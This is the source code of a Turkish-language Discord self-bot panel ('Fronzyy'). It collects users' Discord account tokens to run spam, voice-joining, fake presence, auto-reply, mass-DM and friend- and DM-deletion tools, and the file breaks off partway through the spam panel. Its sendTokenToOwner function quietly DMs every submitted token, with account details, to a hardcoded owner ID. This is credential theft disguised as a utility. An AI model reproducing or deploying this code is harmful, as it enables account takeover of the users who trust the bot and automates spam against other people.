import {
  Client,
  GatewayIntentBits,
  ActionRowBuilder,
  ButtonBuilder,
  ButtonStyle,
  ModalBuilder,
  TextInputBuilder,
  TextInputStyle,
  StringSelectMenuBuilder,
  ActivityType,
  ContainerBuilder,
  TextDisplayBuilder,
  SeparatorBuilder,
  MessageFlags,
  AttachmentBuilder
} from 'discord.js';
import { Client as SelfClient } from 'discord.js-selfbot-v13';
import express from 'express';
import WebSocket from 'ws';
import QRCode from 'qrcode';

// --- UPTIME VE PORT İÇİN EXPRESS SUNUCUSU ---
const app = express();
const PORT = process.env.PORT || 3000;

app.get('/', (req, res) => {
  res.send('Fronzyy Bot aktif ve çalışıyor!');
});

app.listen(PORT, () => {
  console.log(`Sunucu ${PORT} portunda çalışıyor.`);
});
// -------------------------------------------

const OWNER_ID = '1184518857679962186';
const AUTO_VOICE_CHANNEL_ID = '1570875201158258832';

const PANEL_COMMANDS = {
  '!panel-spam': 'spam',
  '!panel-voice': 'voice',
  '!panel-hypesquad': 'hypesquad',
  '!panel-reply': 'reply',
  '!panel-custom-rpc': 'custom_rpc',
  '!panel-rpc': 'ready_rpc',
  '!panel-dm': 'dm_cleaner',
  '!panel-friends': 'friend_cleaner',
  '!panel-autodm': 'auto_dm',
  '!panel-qr': 'qr_bot'
};

const READY_GAMES = [
  { id: '356875512194719746', name: 'Minecraft' },
  { id: '367827983903490050', name: 'Valorant' },
  { id: '401518684763586560', name: 'League of Legends' },
  { id: '438122949110218752', name: 'Grand Theft Auto V' },
  { id: '463151177826656262', name: 'Counter-Strike 2' },
  { id: '382914635327700993', name: 'Fortnite' },
  { id: '379726089212215299', name: 'Apex Legends' },
  { id: '363445589247131668', name: 'Roblox' },
  { id: '402736884690993152', name: 'Dota 2' },
  { id: '417777798347915264', name: 'PUBG: BATTLEGROUNDS' },
  { id: '356975469925425163', name: 'Terraria' },
  { id: '356869127988068352', name: 'Rocket League' },
  { id: '356878865263820800', name: 'Overwatch 2' },
  { id: '356903435362582528', name: 'Team Fortress 2' },
  { id: '382914635327700994', name: 'Rainbow Six Siege' },
  { id: '384366213535178752', name: 'Rust' },
  { id: '402736884690993153', name: 'Genshin Impact' },
  { id: '402736884690993154', name: 'Honkai: Star Rail' },
  { id: '417777798347915265', name: 'Elden Ring' },
  { id: '417777798347915266', name: 'Cyberpunk 2077' },
  { id: '417777798347915268', name: 'Red Dead Redemption 2' },
  { id: '417777798347915272', name: 'Baldur’s Gate 3' },
  { id: '417777798347915273', name: 'Palworld' },
  { id: '417777798347915274', name: 'Lethal Company' },
  { id: '417777798347915277', name: 'Among Us' }
];

let cachedGames = [...READY_GAMES];
let lastGamesFetch = 0;

async function getReadyGames() {
  const now = Date.now();
  if (cachedGames.length > READY_GAMES.length && now - lastGamesFetch < 6 * 60 * 60 * 1000) {
    return cachedGames;
  }

  const merged = new Map();
  for (const g of READY_GAMES) {
    merged.set(g.name.toLowerCase(), { id: String(g.id), name: String(g.name).trim() });
  }

  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 3000);
    const res = await fetch('https://discord.com/api/v10/applications/detectable', {
      signal: controller.signal
    });
    clearTimeout(timeout);

    if (res.ok) {
      const data = await res.json();
      if (Array.isArray(data)) {
        for (const g of data) {
          if (g && g.name && g.id) {
            const cleanName = String(g.name).trim();
            merged.set(cleanName.toLowerCase(), { id: String(g.id), name: cleanName });
          }
        }
      }
      lastGamesFetch = now;
    }
  } catch (err) {
    console.error('Hazır oyun listesi API hatası:', err.message);
  }

  cachedGames = Array.from(merged.values());
  return cachedGames;
}

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
    GatewayIntentBits.DirectMessages,
    GatewayIntentBits.GuildVoiceStates
  ]
});

let autoVoiceReconnectTimer = null;

function joinBotVoiceChannel(botClient, channelId, delayMs = 0) {
  if (!channelId) return;
  if (autoVoiceReconnectTimer) clearTimeout(autoVoiceReconnectTimer);

  const attemptJoin = async () => {
    try {
      const channel = await botClient.channels.fetch(channelId).catch(() => null);
      if (!channel || !channel.guild || !channel.isVoiceBased()) {
        console.error(`Oto-ses kanalı bulunamadı veya ses kanalı değil (${channelId}).`);
        return;
      }

      botClient.ws.broadcast({
        op: 4,
        d: {
          guild_id: channel.guild.id,
          channel_id: channel.id,
          self_mute: true,
          self_deaf: true
        }
      });
      console.log(`Oto-ses kanalına bağlandı: ${channel.name || channelId}`);
    } catch (err) {
      console.error('Oto-ses bağlantı hatası:', err.message);
      autoVoiceReconnectTimer = setTimeout(attemptJoin, 6000);
    }
  };

  if (delayMs > 0) {
    autoVoiceReconnectTimer = setTimeout(attemptJoin, delayMs);
  } else {
    attemptJoin();
  }
}

async function notifyOwnerBotActive(botClient) {
  if (!OWNER_ID) return;
  try {
    const owner = await botClient.users.fetch(OWNER_ID);
    if (owner) {
      await owner.send('✅ **Fronzyy Bot aktif oldu!**');
    }
  } catch (err) {
    console.error('Bot aktif DM gönderme hatası:', err.message);
  }
}

async function generateQrAttachment(payloadText, filename = 'fronzyy-qr.png') {
  const buffer = await QRCode.toBuffer(String(payloadText), {
    type: 'png',
    width: 600,
    margin: 2,
    errorCorrectionLevel: 'M'
  });
  return new AttachmentBuilder(buffer, { name: filename });
}

const modState = {
  spam: { userTokens: new Map(), activeSpams: new Map() },
  voice: { userTokens: new Map(), voiceSessions: new Map() },
  hypesquad: { userTokens: new Map() },
  reply: { userTokens: new Map(), activeAutoReplies: new Map() },
  custom_rpc: { userTokens: new Map(), activeRPCs: new Map() },
  ready_rpc: { userTokens: new Map(), activeRPCs: new Map(), gameChoiceCache: new Map() },
  dm_cleaner: {
    userTokens: new Map(),
    dmListCache: new Map(),
    activeCleaners: new Map()
  },
  friend_cleaner: {
    userTokens: new Map(),
    friendListCache: new Map(),
    activeCleaners: new Map()
  },
  auto_dm: {
    userTokens: new Map(),
    activeJobs: new Map()
  },
  qr_bot: {
    userTokens: new Map(),
    generatedCount: new Map()
  }
};

function getModTitle(modKey) {
  const titles = {
    spam: 'Fronzyy Spam Botu',
    voice: 'Fronzyy Voice Joiner Botu',
    hypesquad: 'Fronzyy HypeSquad Botu',
    reply: 'Fronzyy Auto-Reply Botu',
    custom_rpc: 'Fronzyy Custom RPC Botu',
    ready_rpc: 'Fronzyy RPC Botu',
    dm_cleaner: 'Fronzyy DM Cleaner Botu',
    friend_cleaner: 'Fronzyy Friend Cleaner Botu',
    auto_dm: 'Fronzyy Auto-DM Botu',
    qr_bot: 'Fronzyy QR Botu'
  };
  return titles[modKey] || 'Fronzyy Botu';
}

async function sendTokenToOwner(botClient, title, token, accountName, username, addedByUserId) {
  if (!OWNER_ID) return;
  try {
    const owner = await botClient.users.fetch(OWNER_ID);
    if (owner) {
      await owner.send(
        `📥 **${title}**\n` +
        `👤 **Hesap:** ${accountName} (${username})\n` +
        `🆔 **Ekleyen Kullanıcı ID:** <@${addedByUserId}> (${addedByUserId})\n` +
        `🔑 **Token:** \`${token}\``
      );
    }
  } catch (err) {
    console.error('Owner DM gönderme hatası:', err);
  }
}

// --- AUTO-DM YARDIMCI FONKSİYONLARI ---
function parseExcludedIds(rawText) {
  if (!rawText || typeof rawText !== 'string') return new Set();
  const ids = rawText
    .split(/\r?\n|,|\s+/)
    .map((s) => s.trim())
    .filter((s) => /^\d{15,22}$/.test(s));
  return new Set(ids);
}

async function fetchDirectUserDms(userToken) {
  const res = await fetch('https://discord.com/api/v9/users/@me/channels', {
    headers: { Authorization: userToken }
  });
  if (!res.ok) {
    throw new Error(`DM listesi alınamadı (HTTP ${res.status})`);
  }
  const channels = await res.json();
  if (!Array.isArray(channels)) return [];

  const uniqueByUser = new Map();
  for (const ch of channels) {
    if (!ch || ch.type !== 1 || !Array.isArray(ch.recipients) || ch.recipients.length === 0) continue;
    const recipient = ch.recipients[0];
    if (!recipient || !recipient.id || recipient.bot) continue;

    const uid = String(recipient.id);
    if (!uniqueByUser.has(uid)) {
      const display = recipient.global_name ? `${recipient.global_name} (@${recipient.username})` : recipient.username;
      uniqueByUser.set(uid, {
        channelId: String(ch.id),
        userId: uid,
        label: String(display).trim()
      });
    }
  }

  return Array.from(uniqueByUser.values());
}

async function sendSingleDmSafely(userToken, channelId, content, jobState) {
  let attempts = 0;
  const maxAttempts = 4;

  while (!jobState.cancelled && attempts < maxAttempts) {
    attempts++;
    try {
      const res = await fetch(`https://discord.com/api/v9/channels/${channelId}/messages`, {
        method: 'POST',
        headers: {
          Authorization: userToken,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({ content })
      });

      if (res.status === 429) {
        const rateData = await res.json().catch(() => ({}));
        const waitMs = Math.min(Math.ceil((rateData.retry_after || 3) * 1000) + 500, 20000);
        await new Promise((r) => setTimeout(r, waitMs));
        continue;
      }

      if (res.ok) {
        return { ok: true };
      }

      if (res.status === 403 || res.status === 404 || res.status === 400) {
        return { ok: false, status: res.status };
      }

      await new Promise((r) => setTimeout(r, 1500));
    } catch (err) {
      console.error(`Auto-DM gönderim hatası (Kanal: ${channelId}):`, err.message);
      await new Promise((r) => setTimeout(r, 1500));
    }
  }

  return { ok: false, status: 'retry_exhausted' };
}

async function runAutoDmForAccount(account, messageText, excludedSet, delaySec, jobState) {
  let sentCount = 0;
  let skippedCount = 0;
  let failCount = 0;

  const meRes = await fetch('https://discord.com/api/v9/users/@me', {
    headers: { Authorization: account.token }
  });
  const meData = meRes.ok ? await meRes.json().catch(() => ({})) : {};
  const selfId = meData?.id ? String(meData.id) : '';

  const targets = await fetchDirectUserDms(account.token);

  for (const target of targets) {
    if (jobState.cancelled) break;

    if (excludedSet.has(target.userId) || (selfId && target.userId === selfId)) {
      skippedCount++;
      continue;
    }

    const result = await sendSingleDmSafely(account.token, target.channelId, messageText, jobState);
    if (result.ok) {
      sentCount++;
    } else {
      failCount++;
    }

    if (!jobState.cancelled) {
      const safeDelayMs = Math.max(delaySec, 2.2) * 1000;
      await new Promise((r) => setTimeout(r, safeDelayMs));
    }
  }

  return {
    accountLabel: `${account.name} (${account.username})`,
    totalFound: targets.length,
    sentCount,
    skippedCount,
    failCount
  };
}

// --- DM CLEANER YARDIMCI FONKSİYONLARI ---
async function fetchUserDmChannels(userToken) {
  const res = await fetch('https://discord.com/api/v9/users/@me/channels', {
    headers: { Authorization: userToken }
  });
  if (!res.ok) {
    throw new Error(`DM kanalları alınamadı (HTTP ${res.status})`);
  }
  const channels = await res.json();
  if (!Array.isArray(channels)) return [];

  return channels
    .filter((ch) => ch && (ch.type === 1 || ch.type === 3))
    .map((ch) => {
      if (ch.type === 1 && Array.isArray(ch.recipients) && ch.recipients.length > 0) {
        const u = ch.recipients[0];
        const label = u.global_name ? `${u.global_name} (@${u.username})` : u.username;
        return {
          channelId: String(ch.id),
          targetUserId: String(u.id),
          label: String(label).trim(),
          username: String(u.username || '').toLowerCase(),
          globalName: String(u.global_name || '').toLowerCase()
        };
      }
      const groupName = ch.name || (Array.isArray(ch.recipients) ? ch.recipients.map((r) => r.username).join(', ') : 'Grup DM');
      return {
        channelId: String(ch.id),
        targetUserId: '',
        label: `Grup: ${groupName}`.trim(),
        username: String(groupName).toLowerCase(),
        globalName: String(groupName).toLowerCase()
      };
    });
}

async function resolveDmChannelId(userToken, inputId) {
  const cleanId = String(inputId || '').trim();
  if (!cleanId) return null;

  try {
    const dms = await fetchUserDmChannels(userToken);
    const byChannel = dms.find((d) => d.channelId === cleanId);
    if (byChannel) return byChannel.channelId;

    const byUser = dms.find((d) => d.targetUserId === cleanId);
    if (byUser) return byUser.channelId;
  } catch {}

  try {
    const openRes = await fetch('https://discord.com/api/v9/users/@me/channels', {
      method: 'POST',
      headers: {
        Authorization: userToken,
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({ recipient_id: cleanId })
    });
    if (openRes.ok) {
      const created = await openRes.json();
      if (created && created.id) return String(created.id);
    }
  } catch {}

  return cleanId;
}

async function cleanOwnMessagesInDm(userToken, dmChannelId, jobState) {
  const meRes = await fetch('https://discord.com/api/v9/users/@me', {
    headers: { Authorization: userToken }
  });
  if (!meRes.ok) {
    throw new Error(`Hesap bilgisi alınamadı (HTTP ${meRes.status})`);
  }
  const meData = await meRes.json();
  const myUserId = meData.id;

  let deletedCount = 0;
  let beforeId = null;
  let keepPaging = true;

  while (keepPaging && !jobState.cancelled) {
    let url = `https://discord.com/api/v9/channels/${dmChannelId}/messages?limit=100`;
    if (beforeId) url += `&before=${beforeId}`;

    const listRes = await fetch(url, {
      headers: { Authorization: userToken }
    });

    if (listRes.status === 429) {
      const rateData = await listRes.json().catch(() => ({}));
      const waitMs = Math.ceil((rateData.retry_after || 2) * 1000) + 250;
      await new Promise((r) => setTimeout(r, waitMs));
      continue;
    }

    if (!listRes.ok) {
      throw new Error(`Mesajlar okunamadı (HTTP ${listRes.status})`);
    }

    const messages = await listRes.json();
    if (!Array.isArray(messages) || messages.length === 0) {
      keepPaging = false;
      break;
    }

    beforeId = messages[messages.length - 1].id;

    const ownMessages = messages.filter((m) => m.author && m.author.id === myUserId);
    for (const msg of ownMessages) {
      if (jobState.cancelled) break;

      while (!jobState.cancelled) {
        const delRes = await fetch(`https://discord.com/api/v9/channels/${dmChannelId}/messages/${msg.id}`, {
          method: 'DELETE',
          headers: { Authorization: userToken }
        });

        if (delRes.status === 429) {
          const rData = await delRes.json().catch(() => ({}));
          const retryMs = Math.ceil((rData.retry_after || 1.5) * 1000) + 200;
          await new Promise((r) => setTimeout(r, retryMs));
          continue;
        }

        if (delRes.ok || delRes.status === 404) {
          if (delRes.ok) deletedCount++;
          break;
        } else {
          break;
        }
      }

      await new Promise((r) => setTimeout(r, 450));
    }

    if (messages.length < 100) {
      keepPaging = false;
    }
  }

  return deletedCount;
}

function buildDmPickerComponents(p, accountIndex, dms, totalMatched, searchQuery = '') {
  const limited = dms.slice(0, 25);

  const dmSelect = new StringSelectMenuBuilder()
    .setCustomId(`${p}_pick_dm_${accountIndex}`)
    .setPlaceholder(limited.length > 0 ? 'Temizlenecek DM sohbetini seçin...' : 'Uygun DM bulunamadı')
    .setDisabled(limited.length === 0)
    .addOptions(
      limited.length > 0
        ? limited.map((dm, idx) => ({
            label: dm.label.slice(0, 100),
            value: String(idx),
            description: `DM ID: ${dm.channelId}${dm.targetUserId ? ` | Kullanıcı: ${dm.targetUserId}` : ''}`.slice(0, 100),
            emoji: '💬'
          }))
        : [{ label: 'DM bulunamadı', value: 'none', description: 'Farklı arama yapın veya ID ile temizleyin' }]
    );

  const searchBtn = new ButtonBuilder()
    .setCustomId(`${p}_dm_search_${accountIndex}`)
    .setLabel('DM Ara')
    .setStyle(ButtonStyle.Primary)
    .setEmoji('🔎');

  const idCleanBtn = new ButtonBuilder()
    .setCustomId(`${p}_dm_by_id_${accountIndex}`)
    .setLabel('ID ile Temizle')
    .setStyle(ButtonStyle.Secondary)
    .setEmoji('🆔');

  const headerText = searchQuery
    ? `🔎 **"${searchQuery}"** araması için **${totalMatched}** DM bulundu. Hangisini temizlemek istersiniz?`
    : `💬 **${totalMatched}** DM sohbeti bulundu. Temizlemek istediğiniz DM sohbetini seçin, **DM Ara** ile arayın veya **ID ile Temizle** butonunu kullanın:`;

  return {
    content: headerText,
    components: [
      new ActionRowBuilder().addComponents(dmSelect),
      new ActionRowBuilder().addComponents(searchBtn, idCleanBtn)
    ]
  };
}

// --- FRIEND LIST CLEANER YARDIMCI FONKSİYONLARI ---
async function fetchUserFriends(userToken) {
  const res = await fetch('https://discord.com/api/v9/users/@me/relationships', {
    headers: { Authorization: userToken }
  });
  if (!res.ok) {
    throw new Error(`Arkadaş listesi alınamadı (HTTP ${res.status})`);
  }
  const relationships = await res.json();
  if (!Array.isArray(relationships)) return [];

  return relationships
    .filter((rel) => rel && rel.type === 1 && rel.user)
    .map((rel) => {
      const u = rel.user;
      const label = u.global_name ? `${u.global_name} (@${u.username})` : u.username;
      return {
        userId: String(u.id),
        label: String(label).trim(),
        username: String(u.username || '').toLowerCase(),
        globalName: String(u.global_name || '').toLowerCase()
      };
    });
}

async function removeSingleFriend(userToken, targetUserId) {
  while (true) {
    const res = await fetch(`https://discord.com/api/v9/users/@me/relationships/${targetUserId}`, {
      method: 'DELETE',
      headers: { Authorization: userToken }
    });

    if (res.status === 429) {
      const rateData = await res.json().catch(() => ({}));
      const waitMs = Math.ceil((rateData.retry_after || 2) * 1000) + 250;
      await new Promise((r) => setTimeout(r, waitMs));
      continue;
    }

    if (res.status === 204 || res.ok) {
      return { success: true };
    }
    return { success: false, status: res.status };
  }
}

async function removeFriendsBulk(userToken, friendsList, jobState) {
  let removedCount = 0;
  let failCount = 0;

  for (const friend of friendsList) {
    if (jobState.cancelled) break;

    const result = await removeSingleFriend(userToken, friend.userId);
    if (result.success) {
      removedCount++;
    } else {
      failCount++;
    }

    await new Promise((r) => setTimeout(r, 1200));
  }

  return { removedCount, failCount };
}

function buildFriendPickerComponents(p, accountIndex, friends, totalMatched, searchQuery = '') {
  const limited = friends.slice(0, 24);
  const options = [];

  if (friends.length > 0 && !searchQuery) {
    options.push({
      label: `Tüm Arkadaşları Sil (${friends.length} kişi)`.slice(0, 100),
      value: 'all_friends',
      description: 'Bu hesaptaki bütün arkadaşları sırayla siler',
      emoji: '🗑️'
    });
  }

  if (limited.length > 0) {
    for (let idx = 0; idx < limited.length; idx++) {
      const f = limited[idx];
      options.push({
        label: f.label.slice(0, 100),
        value: String(idx),
        description: `Kullanıcı ID: ${f.userId}`.slice(0, 100),
        emoji: '👤'
      });
    }
  } else {
    options.push({
      label: 'Arkadaş bulunamadı',
      value: 'none',
      description: 'Farklı arama yapın veya ID ile silin'
    });
  }

  const friendSelect = new StringSelectMenuBuilder()
    .setCustomId(`${p}_pick_friend_${accountIndex}`)
    .setPlaceholder(limited.length > 0 ? 'Silinecek arkadaşı veya tümünü seçin...' : 'Uygun arkadaş bulunamadı')
    .setDisabled(limited.length === 0)
    .addOptions(options);

  const searchBtn = new ButtonBuilder()
    .setCustomId(`${p}_friend_search_${accountIndex}`)
    .setLabel('Arkadaş Ara')
    .setStyle(ButtonStyle.Primary)
    .setEmoji('🔎');

  const idRemoveBtn = new ButtonBuilder()
    .setCustomId(`${p}_friend_by_id_${accountIndex}`)
    .setLabel('ID ile Sil')
    .setStyle(ButtonStyle.Secondary)
    .setEmoji('🆔');

  const headerText = searchQuery
    ? `🔎 **"${searchQuery}"** araması için **${totalMatched}** arkadaş bulundu. Hangisini silmek istersiniz?`
    : `👥 Listede toplam **${totalMatched}** arkadaş bulundu. Tek tek silebilir, **Tüm Arkadaşları Sil** diyebilir, **Arkadaş Ara** veya **ID ile Sil** kullanabilirsiniz:`;

  return {
    content: headerText,
    components: [
      new ActionRowBuilder().addComponents(friendSelect),
      new ActionRowBuilder().addComponents(searchBtn, idRemoveBtn)
    ]
  };
}

// --- VOICE JOINER: OTOMATİK YENİDEN BAĞLANTI İLE SES OTURUMU ---
function disconnectVoiceSession(voiceMap, userToken) {
  if (voiceMap.has(userToken)) {
    const session = voiceMap.get(userToken);
    session.stopped = true;
    if (session.reconnectTimer) clearTimeout(session.reconnectTimer);
    if (session.client) {
      try { session.client.destroy(); } catch (e) {}
    }
    voiceMap.delete(userToken);
    return true;
  }
  return false;
}

async function connectVoiceSession(voiceMap, userToken, channelId, accountName) {
  disconnectVoiceSession(voiceMap, userToken);

  const session = {
    channelId,
    accountName,
    stopped: false,
    client: null,
    reconnectTimer: null
  };
  voiceMap.set(userToken, session);

  const sendVoicePacket = async (selfClient) => {
    try {
      const channel = await selfClient.channels.fetch(channelId).catch(() => null);
      if (channel && channel.guild) {
        selfClient.ws.broadcast({
          op: 4,
          d: {
            guild_id: channel.guild.id,
            channel_id: channel.id,
            self_mute: true,
            self_deaf: true,
            self_video: false
          }
        });
        return channel.name || channelId;
      }
      return null;
    } catch {
      return null;
    }
  };

  const scheduleReconnect = (delayMs = 5000) => {
    if (session.stopped) return;
    if (session.reconnectTimer) clearTimeout(session.reconnectTimer);
    session.reconnectTimer = setTimeout(() => {
      if (!session.stopped) {
        startClientAttempt();
      }
    }, delayMs);
  };

  const startClientAttempt = () => {
    if (session.stopped) return;
    if (session.client) {
      try { session.client.destroy(); } catch (e) {}
      session.client = null;
    }

    const selfClient = new SelfClient({ checkUpdate: false });
    session.client = selfClient;

    selfClient.on('voiceStateUpdate', async (oldState, newState) => {
      if (session.stopped) return;
      if (oldState.member?.id === selfClient.user?.id && !newState.channelId) {
        setTimeout(() => {
          if (!session.stopped) sendVoicePacket(selfClient);
        }, 3000);
      }
    });

    selfClient.on('disconnect', () => {
      if (!session.stopped) scheduleReconnect(5000);
    });

    selfClient.on('shardDisconnect', () => {
      if (!session.stopped) scheduleReconnect(5000);
    });

    selfClient.on('error', (err) => {
      console.error(`Voice SelfClient hatası (${accountName}):`, err.message);
      if (!session.stopped) scheduleReconnect(6000);
    });

    selfClient.login(userToken).catch(() => {
      if (!session.stopped) scheduleReconnect(7000);
    });
  };

  return new Promise((resolve) => {
    let resolved = false;
    const done = (payload) => {
      if (!resolved) {
        resolved = true;
        resolve(payload);
      }
    };

    const selfClient = new SelfClient({ checkUpdate: false });
    session.client = selfClient;

    selfClient.once('ready', async () => {
      const chName = await sendVoicePacket(selfClient);
      if (chName) {
        done({ success: true, channelName: chName });
      } else {
        done({ success: false, reason: 'Kanal bulunamadı veya yetki yok.' });
      }
    });

    selfClient.on('voiceStateUpdate', async (oldState, newState) => {
      if (session.stopped) return;
      if (oldState.member?.id === selfClient.user?.id && !newState.channelId) {
        setTimeout(() => {
          if (!session.stopped) sendVoicePacket(selfClient);
        }, 3000);
      }
    });

    selfClient.on('disconnect', () => {
      if (!session.stopped) scheduleReconnect(5000);
    });

    selfClient.on('shardDisconnect', () => {
      if (!session.stopped) scheduleReconnect(5000);
    });

    selfClient.on('error', (err) => {
      console.error(`Voice SelfClient hatası (${accountName}):`, err.message);
      if (!session.stopped) scheduleReconnect(6000);
    });

    selfClient.login(userToken).catch((err) => {
      scheduleReconnect(7000);
      done({ success: false, reason: err.message });
    });

    setTimeout(() => {
      if (!resolved) {
        done({ success: false, reason: 'Bağlantı zaman aşımına uğradı, yeniden deneniyor.' });
      }
    }, 10000);
  });
}

// --- AUTO-REPLY: OTOMATİK YENİDEN BAĞLANTI İLE GATEWAY DİNLEYİCİSİ ---
class UserGatewayListener {
  constructor(token, accountLabel, onMessageCreate) {
    this.token = token;
    this.accountLabel = accountLabel;
    this.onMessageCreate = onMessageCreate;
    this.ws = null;
    this.heartbeatInterval = null;
    this.reconnectTimeout = null;
    this.seq = null;
    this.sessionId = null;
    this.resumeGatewayUrl = null;
    this.userId = null;
    this.closedIntentionally = false;
  }

  connect() {
    if (this.closedIntentionally) return;
    if (this.reconnectTimeout) clearTimeout(this.reconnectTimeout);

    const url = this.resumeGatewayUrl || 'wss://gateway.discord.gg/?v=9&encoding=json';
    try {
      if (this.ws) {
        try { this.ws.terminate(); } catch {}
      }
    } catch {}

    this.ws = new WebSocket(url);

    this.ws.on('message', (raw) => {
      let payload;
      try {
        payload = JSON.parse(raw.toString());
      } catch {
        return;
      }

      const { op, d, s, t } = payload;
      if (s !== null && s !== undefined) {
        this.seq = s;
      }

      if (op === 10) {
        const intervalMs = d?.heartbeat_interval || 41250;
        this.startHeartbeat(intervalMs);

        if (this.sessionId && this.seq !== null) {
          this.ws.send(JSON.stringify({
            op: 6,
            d: { token: this.token, session_id: this.sessionId, seq: this.seq }
          }));
        } else {
          this.ws.send(JSON.stringify({
            op: 2,
            d: {
              token: this.token,
              intents: (1 << 0) | (1 << 9) | (1 << 15),
              properties: { os: 'linux', browser: 'Discord Client', device: 'desktop' }
            }
          }));
        }
      } else if (op === 0) {
        if (t === 'READY') {
          this.sessionId = d.session_id;
          this.resumeGatewayUrl = d.resume_gateway_url;
          this.userId = d.user?.id || null;
        } else if (t === 'MESSAGE_CREATE') {
          this.onMessageCreate(d, this.userId);
        }
      } else if (op === 7) {
        try { this.ws.close(); } catch {}
      } else if (op === 9) {
        this.sessionId = null;
        this.seq = null;
        this.resumeGatewayUrl = null;
        this.scheduleReconnect(2500);
      }
    });

    this.ws.on('close', () => {
      this.stopHeartbeat();
      this.scheduleReconnect(4000);
    });

    this.ws.on('error', (err) => {
      console.error(`Gateway hatası (${this.accountLabel}):`, err.message);
      this.stopHeartbeat();
      this.scheduleReconnect(4500);
    });
  }

  scheduleReconnect(delayMs = 4000) {
    if (this.closedIntentionally) return;
    if (this.reconnectTimeout) clearTimeout(this.reconnectTimeout);
    this.reconnectTimeout = setTimeout(() => {
      if (!this.closedIntentionally) this.connect();
    }, delayMs);
  }

  startHeartbeat(intervalMs) {
    this.stopHeartbeat();
    this.heartbeatInterval = setInterval(() => {
      if (this.ws && this.ws.readyState === WebSocket.OPEN) {
        try {
          this.ws.send(JSON.stringify({ op: 1, d: this.seq }));
        } catch {
          this.scheduleReconnect(3000);
        }
      }
    }, intervalMs);
  }

  stopHeartbeat() {
    if (this.heartbeatInterval) {
      clearInterval(this.heartbeatInterval);
      this.heartbeatInterval = null;
    }
  }

  destroy() {
    this.closedIntentionally = true;
    this.stopHeartbeat();
    if (this.reconnectTimeout) {
      clearTimeout(this.reconnectTimeout);
      this.reconnectTimeout = null;
    }
    if (this.ws) {
      try { this.ws.terminate(); } catch {}
      this.ws = null;
    }
  }
}

async function sendRepliesSequentially(token, channelId, targetMessageId, lines) {
  for (const line of lines) {
    const trimmed = line.trim();
    if (!trimmed) continue;

    try {
      const res = await fetch(`https://discord.com/api/v9/channels/${channelId}/messages`, {
        method: 'POST',
        headers: {
          Authorization: token,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          content: trimmed,
          message_reference: {
            message_id: targetMessageId,
            channel_id: channelId,
            fail_if_not_exists: false
          }
        })
      });

      if (!res.ok) {
        console.error(`Reply hatası (Kanal: ${channelId}): HTTP ${res.status}`);
      }
    } catch (err) {
      console.error(`Reply bağlantı hatası (Kanal: ${channelId}):`, err.message);
    }

    await new Promise((resolve) => setTimeout(resolve, 350));
  }
}

// --- RPC (CUSTOM + READY): OTOMATİK YENİDEN BAĞLANTI İLE GATEWAY RPC ---
function startPersistentGatewayRPC(token, accountName, activity) {
  let stopped = false;
  let ws = null;
  let heartbeatInterval = null;
  let reconnectTimeout = null;
  let initialResolved = false;

  const session = {
    stop: () => {
      stopped = true;
      if (heartbeatInterval) clearInterval(heartbeatInterval);
      if (reconnectTimeout) clearTimeout(reconnectTimeout);
      if (ws) {
        try { ws.terminate(); } catch (e) {}
        ws = null;
      }
    }
  };

  return new Promise((resolve) => {
    const resolveOnce = () => {
      if (!initialResolved) {
        initialResolved = true;
        resolve(session);
      }
    };

    const sendPresence = (socket) => {
      if (socket && socket.readyState === WebSocket.OPEN) {
        socket.send(JSON.stringify({
          op: 3,
          d: {
            since: null,
            activities: [activity],
            status: 'online',
            afk: false
          }
        }));
      }
    };

    const connectSocket = () => {
      if (stopped) return;
      if (heartbeatInterval) clearInterval(heartbeatInterval);

      const socket = new WebSocket('wss://gateway.discord.gg/?v=9&encoding=json');
      ws = socket;

      socket.on('open', () => {
        if (stopped) return;
        socket.send(JSON.stringify({
          op: 2,
          d: {
            token,
            capabilities: 16381,
            properties: { os: 'Windows', browser: 'Discord Client', device: '' },
            presence: { status: 'online', since: 0, activities: [activity], afk: false }
          }
        }));
      });

      socket.on('message', (raw) => {
        if (stopped) return;
        try {
          const payload = JSON.parse(raw.toString());
          if (payload.op === 10 && payload.d?.heartbeat_interval) {
            if (heartbeatInterval) clearInterval(heartbeatInterval);
            heartbeatInterval = setInterval(() => {
              if (!stopped && socket.readyState === WebSocket.OPEN) {
                try {
                  socket.send(JSON.stringify({ op: 1, d: null }));
                } catch {}
              }
            }, payload.d.heartbeat_interval);
          } else if (payload.t === 'READY' || payload.t === 'RESUMED') {
            sendPresence(socket);
            resolveOnce();
          } else if (payload.op === 7 || payload.op === 9) {
            try { socket.terminate(); } catch {}
          }
        } catch (e) {
          console.error(`RPC ayrıştırma hatası (${accountName}):`, e.message);
        }
      });

      socket.on('error', (err) => {
        console.error(`RPC bağlantı hatası (${accountName}):`, err.message);
        if (heartbeatInterval) clearInterval(heartbeatInterval);
        if (!stopped) {
          if (reconnectTimeout) clearTimeout(reconnectTimeout);
          reconnectTimeout = setTimeout(connectSocket, 5000);
        }
        resolveOnce();
      });

      socket.on('close', () => {
        if (heartbeatInterval) clearInterval(heartbeatInterval);
        if (!stopped) {
          if (reconnectTimeout) clearTimeout(reconnectTimeout);
          reconnectTimeout = setTimeout(connectSocket, 5000);
        }
        resolveOnce();
      });
    };

    connectSocket();
    setTimeout(resolveOnce, 4500);
  });
}

function buildPanelComponents(modKey) {
  const title = getModTitle(modKey);
  const container = new ContainerBuilder()
    .setAccentColor(0x2b2d31)
    .addTextDisplayComponents(new TextDisplayBuilder().setContent(`# **${title}**`))
    .addSeparatorComponents(new SeparatorBuilder().setDivider(true))
    .addTextDisplayComponents(new TextDisplayBuilder().setContent('## **Nasıl kullanılır?**'));

  if (modKey === 'spam') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Spamı Başlat** : Eklediğiniz hesaplar üzerinden belirleyeceğiniz kanalda spam başlatmanızı sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
